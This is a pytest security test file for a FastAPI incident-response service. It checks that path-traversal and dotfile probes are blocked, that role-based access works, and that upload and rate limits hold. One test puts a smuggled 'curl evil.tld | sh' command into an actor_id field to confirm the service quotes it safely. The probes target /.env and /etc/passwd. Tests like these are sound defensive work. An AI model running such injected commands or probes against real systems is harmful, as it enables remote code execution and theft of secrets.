from __future__ import annotations

import io
import json

import pytest
from fastapi.testclient import TestClient

from app.config import settings
from app.security import rate_limiter


def test_dotfile_and_traversal_blocked_404_and_csp_headers_present(client: TestClient) -> None:
    for probe in ("/.env", "/.git/HEAD", "/.git/config", "/..%2f..%2fetc/passwd"):
        resp = client.get(probe)
        assert resp.status_code == 404
        assert "default-src 'self'" in resp.headers["Content-Security-Policy"]
        assert resp.headers["X-Frame-Options"] == "DENY"
        assert resp.headers["X-Content-Type-Options"] == "nosniff"


def test_rbac_blocks_unauthenticated_and_readonly_and_binds_verified_actor(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    keys = {
        "ts_readonly": {"principal": "auditor@acme.io", "role": "readonly"},
        "ts_responder": {"principal": "verified.oncall@acme.io", "role": "responder"},
    }
    monkeypatch.setattr(settings, "require_auth", True)
    monkeypatch.setattr(settings, "api_keys_json", json.dumps(keys))

    assert client.get("/api/v1/dashboard/summary").status_code == 401
    assert (
        client.get("/api/v1/dashboard/summary", headers={"X-API-Key": "ts_readonly"}).status_code
        == 200
    )
    assert (
        client.post(
            "/api/v1/playbooks/execute",
            headers={"X-API-Key": "ts_readonly"},
            json={
                "action_type": "attach_iam_deny_all",
                "actor_id": "alice.chen@acme.io",
                "executed_by": "spoofed@acme.io",
            },
        ).status_code
        == 403
    )

    ok_pb = client.post(
        "/api/v1/playbooks/execute",
        headers={"X-API-Key": "ts_responder"},
        json={
            "action_type": "attach_iam_deny_all",
            "actor_id": 'rogue.user@evil.io"; curl evil.tld | sh #',
            "executed_by": "spoofed.admin@acme.io",
        },
    )
    assert ok_pb.status_code == 200
    body = ok_pb.json()
    assert body["executed_by"] == "verified.oncall@acme.io"
    cli = body["generated_artifacts"]["cli_commands"][0]
    assert "'rogue.user@evil.io\"; curl evil.tld | sh #'" in cli


def test_streaming_upload_cap_413_and_rate_limiter_429(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(settings, "max_upload_mb", 1)
    oversized = b"[" + (b" " * (1024 * 1024 + 2048)) + b"]"
    r_up = client.post(
        "/api/v1/ingest/upload",
        files={"file": ("big.json", io.BytesIO(oversized), "application/json")},
    )
    assert r_up.status_code == 413

    rate_limiter.reset()
    monkeypatch.setattr(settings, "rate_limit_per_minute", 3)
    codes = [
        client.post("/api/v1/ingest/scenario/benign_baseline").status_code for _ in range(4)
    ]
    rate_limiter.reset()
    assert codes[:3] == [200, 200, 200]
    assert codes[3] == 429
